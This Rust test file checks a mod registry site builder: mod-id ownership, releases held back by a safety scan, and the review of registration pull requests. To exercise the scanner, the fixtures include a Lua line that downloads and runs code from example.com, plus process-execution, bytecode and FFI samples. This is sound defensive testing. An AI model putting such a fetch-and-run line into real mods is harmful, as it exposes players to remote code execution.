//! Mod id ownership, held releases and the review of a registration pull request, against
//! recorded fixtures.
use qm_site_builder::review::{review, PrFile, Review, ReviewInput, Verdict};
use qm_site_builder::source::FixtureSource;
use qm_site_builder::{build_with, read_denylist, read_registry, Build, Owners, State};
use serde_json::json;
use std::path::{Path, PathBuf};

const SITE: &str = "https://gamiseus.github.io";
const NOW: &str = "2026-11-12T12:00:00Z";

/// A recorded GitHub and a `registry/` folder, in their own folder under the test target.
struct Fx {
    root: PathBuf,
    topic: Vec<String>,
}

impl Fx {
    fn new(name: &str) -> Self {
        let root = Path::new(env!("CARGO_TARGET_TMPDIR"))
            .join("qmsb-reg")
            .join(name);
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("registry")).unwrap();
        Self {
            root,
            topic: Vec::new(),
        }
    }

    fn put(&self, rel: &str, text: &str) {
        let p = self.root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    /// A repository with one mod at its root that publishes itself, and a release of it.
    /// `files` are added to the release archive.
    fn mod_repo(
        &mut self,
        full: &str,
        id: &str,
        version: &str,
        created: &str,
        topic: bool,
        files: &[(&str, &str)],
    ) {
        if topic && !self.topic.contains(&full.to_string()) {
            self.topic.push(full.to_string());
            self.put("topic.json", &serde_json::to_string(&self.topic).unwrap());
        }
        let topics: &[&str] = if topic { &["quartermaster-mod"] } else { &[] };
        self.put(
            &format!("repos/{full}/repo.json"),
            &json!({ "full_name": full, "default_branch": "main", "topics": topics, "created_at": created }).to_string(),
        );
        self.put(
            &format!("repos/{full}/files/mod.json"),
            &json!({ "id": id, "name": format!("Mod {id}"), "version": version }).to_string(),
        );
        self.put(
            &format!("repos/{full}/files/qm.toml"),
            &format!("[manifest]\nversion = \"{version}\"\n\n[publish]\nrepository = \"{full}\"\n"),
        );
        let extra: serde_json::Map<String, serde_json::Value> = files
            .iter()
            .map(|(path, text)| (path.to_string(), json!(text)))
            .collect();
        self.put(
            &format!("repos/{full}/release.json"),
            &json!({ "tag": format!("v{version}"), "published_at": "2026-11-01T00:00:00Z",
                "assets": [{ "name": format!("{id}.zip"), "mods": [{ "id": id, "name": format!("Mod {id}"), "version": version }], "files": extra }] })
            .to_string(),
        );
    }

    fn user(&self, login: &str, created: &str, orgs: &[&str]) {
        self.put(
            &format!("users/{login}.json"),
            &json!({ "created_at": created, "orgs": orgs }).to_string(),
        );
    }

    fn src(&self) -> FixtureSource {
        FixtureSource::new(&self.root)
    }

    fn registry_dir(&self) -> PathBuf {
        self.root.join("registry")
    }

    fn build(&self, state: &State) -> Build {
        let dir = self.registry_dir();
        build_with(
            &self.src(),
            &read_registry(&dir).unwrap(),
            &read_denylist(&dir.join("denylist.txt")),
            SITE,
            NOW,
            state,
        )
        .unwrap()
    }
}

fn listed(b: &Build) -> Vec<(String, String, String)> {
    b.index
        .mods
        .iter()
        .map(|m| (m.id.clone(), m.repository.clone(), m.latest_version.clone()))
        .collect()
}

fn row(id: &str, repo: &str, version: &str) -> (String, String, String) {
    (id.into(), repo.into(), version.into())
}

fn problems(b: &Build, full: &str) -> String {
    b.reports
        .iter()
        .filter(|r| r.full_name == full)
        .flat_map(|r| r.problems.clone())
        .collect::<Vec<_>>()
        .join("\n")
}

/// The launcher matches updates by mod id, so an id must never move to another repository:
/// not to one whose name sorts first, and not while its owner's release is broken.
/// The index names the QuarterMaster each release needs, from its mod.json.
#[test]
fn the_index_names_the_quartermaster_a_release_needs() {
    let mut fx = Fx::new("min-qm");
    fx.mod_repo(
        "zed/guns",
        "guns",
        "1.0.0",
        "2020-01-01T00:00:00Z",
        true,
        &[],
    );
    fx.mod_repo(
        "zed/maps",
        "maps",
        "1.0.0",
        "2020-01-01T00:00:00Z",
        true,
        &[],
    );
    fx.put(
        "repos/zed/guns/release.json",
        &json!({ "tag": "v1.0.0", "published_at": "2026-11-01T00:00:00Z",
            "assets": [{ "name": "guns.zip", "mods": [{ "id": "guns", "name": "Mod guns", "version": "1.0.0",
                "min_qm": "2.6.0", "qm_features": ["tp_cap"] }] }] })
        .to_string(),
    );
    let b = fx.build(&State::default());
    let entry = |id: &str| b.index.mods.iter().find(|m| m.id == id).unwrap().clone();
    assert_eq!(entry("guns").min_qm.as_deref(), Some("2.6.0"));
    assert_eq!(entry("guns").qm_features, ["tp_cap"]);
    assert_eq!(entry("maps").min_qm, None);
    let text = serde_json::to_string(&entry("maps")).unwrap();
    assert!(
        !text.contains("min_qm") && !text.contains("qm_features"),
        "{text}"
    );
}

#[test]
fn a_mod_id_stays_with_the_repository_that_listed_it_first() {
    let mut fx = Fx::new("owners");
    fx.mod_repo(
        "zed/guns",
        "guns",
        "1.0.0",
        "2020-01-01T00:00:00Z",
        true,
        &[],
    );
    let first = fx.build(&State::default());
    assert_eq!(listed(&first), [row("guns", "zed/guns", "1.0.0")]);
    assert_eq!(
        first.owners.get("guns").map(String::as_str),
        Some("zed/guns")
    );

    // Another repository, earlier in the alphabet, publishes the same id at a higher version.
    fx.mod_repo(
        "aaa/steal",
        "guns",
        "9.0.0",
        "2026-11-10T00:00:00Z",
        true,
        &[],
    );
    let state = State {
        owners: Some(&first.owners),
        previous: None,
    };
    let second = fx.build(&state);
    assert_eq!(listed(&second), [row("guns", "zed/guns", "1.0.0")]);
    assert!(
        problems(&second, "aaa/steal").contains("The mod id `guns` belongs to `zed/guns`"),
        "{}",
        problems(&second, "aaa/steal")
    );

    // With only the previous index to go by, the id is still the listed repository's.
    let state = State {
        owners: None,
        previous: Some(&first.index),
    };
    assert_eq!(
        listed(&fx.build(&state)),
        [row("guns", "zed/guns", "1.0.0")]
    );

    // While the owner's release is broken, nobody else gets the id.
    std::fs::remove_file(fx.root.join("repos/zed/guns/release.json")).unwrap();
    let state = State {
        owners: Some(&first.owners),
        previous: Some(&first.index),
    };
    let broken = fx.build(&state);
    assert!(listed(&broken).is_empty(), "{:?}", listed(&broken));
    assert_eq!(
        broken.owners.get("guns").map(String::as_str),
        Some("zed/guns")
    );
}

/// With nothing recorded, a registered repository comes before a discovered one, and the older
/// repository before the newer; the name decides last.
#[test]
fn an_unowned_id_goes_to_the_registered_then_the_older_repository() {
    let mut fx = Fx::new("unowned");
    fx.mod_repo(
        "zed/guns",
        "guns",
        "1.0.0",
        "2020-01-01T00:00:00Z",
        true,
        &[],
    );
    fx.mod_repo(
        "aaa/steal",
        "guns",
        "9.0.0",
        "2026-11-10T00:00:00Z",
        true,
        &[],
    );
    let b = fx.build(&State::default());
    assert_eq!(
        listed(&b),
        [row("guns", "zed/guns", "1.0.0")],
        "the older repository"
    );

    // The newer one registers; the older is only discovered.
    fx.put("registry/aaa.toml", "repository = \"aaa/steal\"\n");
    let b = fx.build(&State::default());
    assert_eq!(
        listed(&b),
        [row("guns", "aaa/steal", "9.0.0")],
        "the registered repository"
    );

    // The site's owner can assign an id by hand.
    fx.put("registry/ids.toml", "guns = \"zed/guns\"\n");
    let ids: Owners = qm_site_builder::read_id_overrides(&fx.registry_dir()).unwrap();
    let state = State {
        owners: Some(&ids),
        previous: None,
    };
    assert_eq!(
        listed(&fx.build(&state)),
        [row("guns", "zed/guns", "1.0.0")]
    );
    // `ids.toml` is not read as a registration.
    assert_eq!(read_registry(&fx.registry_dir()).unwrap().len(), 1);
}

/// A release the scan holds is not listed. The version listed before it stays, with a note,
/// until the site's owner allows what was found.
#[test]
fn a_held_release_keeps_the_version_before_it() {
    let mut fx = Fx::new("held");
    fx.put("registry/alice.toml", "repository = \"alice/guns\"\n");
    fx.mod_repo(
        "alice/guns",
        "guns",
        "1.0.0",
        "2020-01-01T00:00:00Z",
        false,
        &[],
    );
    let first = fx.build(&State::default());
    assert_eq!(listed(&first), [row("guns", "alice/guns", "1.0.0")]);
    assert!(first.held.is_empty());
    assert!(first.pages[0].scanned && first.pages[0].capabilities.is_empty());

    // 2.0.0 starts running programs.
    fx.mod_repo(
        "alice/guns",
        "guns",
        "2.0.0",
        "2020-01-01T00:00:00Z",
        false,
        &[("guns/run.lua", "os.execute('dir')\n")],
    );
    let state = State {
        owners: Some(&first.owners),
        previous: Some(&first.index),
    };
    let second = fx.build(&state);
    assert_eq!(listed(&second), [row("guns", "alice/guns", "1.0.0")]);
    assert_eq!(second.index.mods[0].sha256, first.index.mods[0].sha256);
    assert_eq!(second.held.len(), 1);
    let h = &second.held[0];
    assert_eq!(
        (h.repository.as_str(), h.held.version.as_str()),
        ("alice/guns", "2.0.0")
    );
    assert!(!h.held.reject);
    assert_eq!(h.held.kinds, ["process_execution"]);
    assert_eq!(h.kept_version.as_deref(), Some("1.0.0"));
    assert!(
        h.held.reasons[0].contains("`guns/run.lua` line 1"),
        "{:?}",
        h.held.reasons
    );
    assert!(second.pages[0]
        .notice
        .as_deref()
        .unwrap()
        .contains("Version 2.0.0"));
    assert!(
        problems(&second, "alice/guns").contains("is held by the safety check (process_execution)")
    );

    // With nothing listed before, a held release is simply not listed.
    let alone = fx.build(&State::default());
    assert!(listed(&alone).is_empty());
    assert_eq!(alone.held[0].kept_version, None);

    // The site's owner allows it for this repository: 2.0.0 is listed.
    fx.put(
        "registry/alice.toml",
        "repository = \"alice/guns\"\nallow = [\"process_execution\"]\n",
    );
    let allowed = fx.build(&state);
    assert_eq!(listed(&allowed), [row("guns", "alice/guns", "2.0.0")]);
    assert!(allowed.held.is_empty());
    assert_eq!(allowed.pages[0].capabilities, ["Running programs"]);

    // A program file is rejected, and allowing something else does not let it through.
    fx.mod_repo(
        "alice/guns",
        "guns",
        "3.0.0",
        "2020-01-01T00:00:00Z",
        false,
        &[("guns/helper.lua", "\u{1b}LJ\u{2}")],
    );
    let third = fx.build(&state);
    assert_eq!(listed(&third), [row("guns", "alice/guns", "1.0.0")]);
    assert!(third.held[0].held.reject);
    assert_eq!(third.held[0].held.kinds, ["bytecode"]);
}

struct Pr<'a> {
    files: Vec<PrFile>,
    content: Option<&'a str>,
    author: &'a str,
    open_prs: u32,
    merged_today: u32,
    owners: Owners,
}

impl<'a> Pr<'a> {
    fn new(path: &str, status: &str, content: &'a str, author: &'a str) -> Self {
        Self {
            files: vec![PrFile {
                filename: path.into(),
                status: status.into(),
            }],
            content: Some(content),
            author,
            open_prs: 1,
            merged_today: 0,
            owners: Owners::new(),
        }
    }

    fn review(&self, fx: &Fx) -> Review {
        let dir = fx.registry_dir();
        let denylist = read_denylist(&dir.join("denylist.txt"));
        review(
            &fx.src(),
            &ReviewInput {
                files: &self.files,
                content: self.content,
                registry_dir: &dir,
                denylist: &denylist,
                author: self.author,
                site_owner: "Gamiseus",
                state: State {
                    owners: Some(&self.owners),
                    previous: None,
                },
                open_prs: self.open_prs,
                merged_today: self.merged_today,
                now: NOW,
                site_url: SITE,
            },
        )
    }
}

/// The author's world for the review tests: two good repositories and an old account.
fn author_fx(name: &str) -> Fx {
    let mut fx = Fx::new(name);
    fx.mod_repo(
        "alice/guns",
        "guns",
        "1.0.0",
        "2024-01-01T00:00:00Z",
        false,
        &[("guns/net.lua", "local s = require('socket')\n")],
    );
    fx.mod_repo(
        "alice/maps",
        "maps",
        "1.0.0",
        "2024-01-01T00:00:00Z",
        false,
        &[],
    );
    fx.user("alice", "2021-05-05T00:00:00Z", &[]);
    fx
}

#[test]
fn a_clean_registration_passes_with_one_repository_or_several() {
    let fx = author_fx("pr-pass");
    let one = Pr::new(
        "registry/alice-guns.toml",
        "added",
        "repository = \"alice/guns\"\n",
        "alice",
    )
    .review(&fx);
    assert_eq!(one.verdict, Verdict::Pass, "{}", one.markdown);
    assert_eq!(one.repositories, ["alice/guns"]);
    assert_eq!(one.listed.len(), 1);
    assert!(
        one.listed[0].contains(
            "**Mod guns** (`guns`) 1.0.0 from `guns.zip` in `alice/guns`. Can do: network access."
        ),
        "{}",
        one.listed[0]
    );
    assert!(
        one.markdown.starts_with("### Registration accepted"),
        "{}",
        one.markdown
    );

    // An author with several repositories lists them in one file.
    let many = Pr::new(
        "registry/alice.toml",
        "added",
        "repositories = [\"alice/guns\", \"alice/maps\"]\ncontact = \"alice@example.com\"\n",
        "Alice",
    )
    .review(&fx);
    assert_eq!(many.verdict, Verdict::Pass, "{}", many.markdown);
    assert_eq!(many.repositories, ["alice/guns", "alice/maps"]);
    assert_eq!(many.listed.len(), 2);
    assert!(
        many.listed[1].contains("Plain sandboxed Lua."),
        "{}",
        many.listed[1]
    );

    // Later they add a repository to their file: only the new one is checked.
    fx.put("registry/alice.toml", "repository = \"alice/old\"\n");
    let more = Pr::new(
        "registry/alice.toml",
        "modified",
        "repositories = [\"alice/old\", \"alice/maps\"]\n",
        "alice",
    )
    .review(&fx);
    assert_eq!(more.verdict, Verdict::Pass, "{}", more.markdown);
    assert_eq!(more.repositories, ["alice/maps"]);
}

#[test]
fn a_malformed_pull_request_is_rejected() {
    let fx = author_fx("pr-shape");
    fx.put("registry/bob-guns.toml", "repository = \"alice/guns\"\n");
    fx.put("registry/denylist.txt", "alice/maps # test\n");
    let good = "repository = \"alice/guns\"\n";
    let reject = |pr: Pr, needle: &str| {
        let r = pr.review(&fx);
        assert_eq!(r.verdict, Verdict::Reject, "{needle}: {}", r.markdown);
        assert!(
            r.rejects.iter().any(|x| x.contains(needle)),
            "{needle} not in {:?}",
            r.rejects
        );
        assert!(
            r.listed.is_empty() && r.repositories.is_empty(),
            "{needle}: {:?}",
            r.listed
        );
    };

    let mut two = Pr::new("registry/alice.toml", "added", good, "alice");
    two.files.push(PrFile {
        filename: ".github/workflows/build.yml".into(),
        status: "modified".into(),
    });
    reject(two, "changes exactly one file");
    reject(
        Pr::new("README.md", "modified", good, "alice"),
        "is not a registration file",
    );
    reject(
        Pr::new("registry/sub/alice.toml", "added", good, "alice"),
        "is not a registration file",
    );
    reject(
        Pr::new(
            "registry/ids.toml",
            "added",
            "guns = \"alice/guns\"\n",
            "alice",
        ),
        "is not a registration file",
    );
    reject(
        Pr::new("registry/alice.toml", "removed", good, "alice"),
        "as removed",
    );
    reject(
        Pr::new("registry/alice.toml", "renamed", good, "alice"),
        "as renamed",
    );
    let mut unread = Pr::new("registry/alice.toml", "added", good, "alice");
    unread.content = None;
    reject(unread, "could not be read");
    let long = format!(
        "repository = \"alice/guns\"\ncontact = \"{}\"\n",
        "x".repeat(3000)
    );
    reject(
        Pr::new("registry/alice.toml", "added", &long, "alice"),
        "at most 2048",
    );
    reject(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repository = alice/guns\n",
            "alice",
        ),
        "not a valid registration file",
    );
    reject(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repository = \"alice/guns\"\nscript = \"x\"\n",
            "alice",
        ),
        "unknown field",
    );
    reject(
        Pr::new(
            "registry/alice.toml",
            "added",
            "contact = \"me\"\n",
            "alice",
        ),
        "lists no repository",
    );
    reject(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repositories = [\"alice/guns\", \"bob/maps\"]\n",
            "alice",
        ),
        "`bob/maps` is not `alice`'s",
    );
    reject(
        Pr::new("registry/carol.toml", "added", good, "alice"),
        "Name the file after the repositories' owner",
    );
    reject(
        Pr::new("registry/alice.toml", "added", good, "alice"),
        "already registered, in `registry/bob-guns.toml`",
    );
    reject(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repository = \"alice/maps\"\n",
            "alice",
        ),
        "`alice/maps` cannot be listed",
    );
}

#[test]
fn a_repository_that_cannot_be_listed_is_rejected() {
    let mut fx = author_fx("pr-repo");
    let reject = |fx: &Fx, repo: &str, needle: &str| {
        let content = format!("repository = \"{repo}\"\n");
        let r = Pr::new("registry/alice.toml", "added", &content, "alice").review(fx);
        assert_eq!(r.verdict, Verdict::Reject, "{needle}: {}", r.markdown);
        assert!(
            r.rejects.iter().any(|x| x.contains(needle)),
            "{needle} not in {:?}",
            r.rejects
        );
    };
    reject(&fx, "alice/nothing", "was not found");
    // No `[publish]` table.
    fx.put(
        "repos/alice/plain/repo.json",
        &json!({ "full_name": "alice/plain", "default_branch": "main" }).to_string(),
    );
    fx.put(
        "repos/alice/plain/files/qm.toml",
        "[manifest]\nversion = \"1.0.0\"\n",
    );
    reject(&fx, "alice/plain", "No `qm.toml` has a `[publish]` table");
    fx.put(
        "repos/alice/gone/repo.json",
        &json!({ "full_name": "alice/gone", "default_branch": "main", "archived": true })
            .to_string(),
    );
    fx.put(
        "repos/alice/gone/files/qm.toml",
        "[manifest]\nversion = \"1.0.0\"\n",
    );
    reject(&fx, "alice/gone", "is archived");
    // A program in the archive, under a harmless name.
    fx.mod_repo(
        "alice/tool",
        "tool",
        "1.0.0",
        "2024-01-01T00:00:00Z",
        false,
        &[(
            "tool/load.lua",
            "loadstring(http.request('https://example.com/a.lua'))()\n",
        )],
    );
    reject(&fx, "alice/tool", "fails the safety check");
    let r = Pr::new(
        "registry/alice.toml",
        "added",
        "repository = \"alice/tool\"\n",
        "alice",
    )
    .review(&fx);
    assert!(
        r.markdown
            .contains("`tool/load.lua` line 1: runs code that it downloads."),
        "{}",
        r.markdown
    );
    assert!(r
        .markdown
        .starts_with("### Registration cannot be accepted yet"));
}

#[test]
fn what_needs_a_person_is_held_for_the_sites_owner() {
    let mut fx = author_fx("pr-hold");
    fx.user("newbie", "2026-11-10T00:00:00Z", &[]);
    fx.user("bob", "2020-01-01T00:00:00Z", &["studio"]);
    fx.user("mallory", "2020-01-01T00:00:00Z", &[]);
    fx.mod_repo(
        "studio/hud",
        "hud",
        "1.0.0",
        "2024-01-01T00:00:00Z",
        false,
        &[],
    );
    fx.mod_repo(
        "newbie/hud2",
        "hud2",
        "1.0.0",
        "2026-11-10T00:00:00Z",
        false,
        &[],
    );
    fx.mod_repo(
        "alice/fast",
        "fast",
        "1.0.0",
        "2024-01-01T00:00:00Z",
        false,
        &[("fast/t.lua", "local ok, ffi = pcall(require, \"ffi\")\n")],
    );
    let good = "repository = \"alice/guns\"\n";
    let hold = |pr: Pr, needle: &str| {
        let r = pr.review(&fx);
        assert_eq!(r.verdict, Verdict::Hold, "{needle}: {}", r.markdown);
        assert!(
            r.holds.iter().any(|x| x.contains(needle)),
            "{needle} not in {:?}",
            r.holds
        );
        assert!(r
            .markdown
            .starts_with("### Registration is waiting for the site's owner"));
    };

    // Someone else's repositories, unless they are a public member of the organization.
    hold(
        Pr::new("registry/alice.toml", "added", good, "mallory"),
        "`mallory` opened this for `alice`'s repositories",
    );
    let org = Pr::new(
        "registry/studio.toml",
        "added",
        "repository = \"studio/hud\"\n",
        "bob",
    )
    .review(&fx);
    assert_eq!(org.verdict, Verdict::Pass, "{}", org.markdown);
    hold(
        Pr::new(
            "registry/studio.toml",
            "added",
            "repository = \"studio/hud\"\n",
            "mallory",
        ),
        "make your membership of it public",
    );

    hold(
        Pr::new(
            "registry/newbie.toml",
            "added",
            "repository = \"newbie/hud2\"\n",
            "newbie",
        ),
        "is 2 days old",
    );
    hold(
        Pr::new("registry/alice.toml", "added", good, "ghost"),
        "could not be read",
    );

    // Limits hold; they never reject.
    let mut many = Pr::new("registry/alice.toml", "added", good, "alice");
    many.open_prs = 4;
    hold(many, "has 4 registrations open");
    let mut busy = Pr::new("registry/alice.toml", "added", good, "alice");
    busy.merged_today = 20;
    hold(busy, "the daily limit");

    // High-rated capabilities wait for `allow`, which only the site's owner sets.
    hold(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repository = \"alice/fast\"\n",
            "alice",
        ),
        "needs the site's owner to allow `native_ffi`",
    );
    hold(
        Pr::new(
            "registry/alice.toml",
            "added",
            "repository = \"alice/fast\"\nallow = [\"native_ffi\"]\n",
            "alice",
        ),
        "`allow` is set by the site's owner",
    );
    let owner = Pr::new(
        "registry/alice.toml",
        "added",
        "repository = \"alice/fast\"\nallow = [\"native_ffi\"]\n",
        "gamiseus",
    )
    .review(&fx);
    assert_eq!(owner.verdict, Verdict::Pass, "{}", owner.markdown);
    assert!(
        owner.listed[0].contains("Can do: native code."),
        "{}",
        owner.listed[0]
    );

    // A mod id another repository already has.
    let mut taken = Pr::new("registry/alice.toml", "added", good, "alice");
    taken.owners.insert("guns".into(), "zed/guns".into());
    hold(taken, "the mod id `guns` is already listed from `zed/guns`");

    // Taking a repository out of a file.
    fx.put(
        "registry/alice.toml",
        "repositories = [\"alice/guns\", \"alice/maps\"]\n",
    );
    hold(
        Pr::new("registry/alice.toml", "modified", good, "alice"),
        "takes `alice/maps` out of the registry",
    );
}
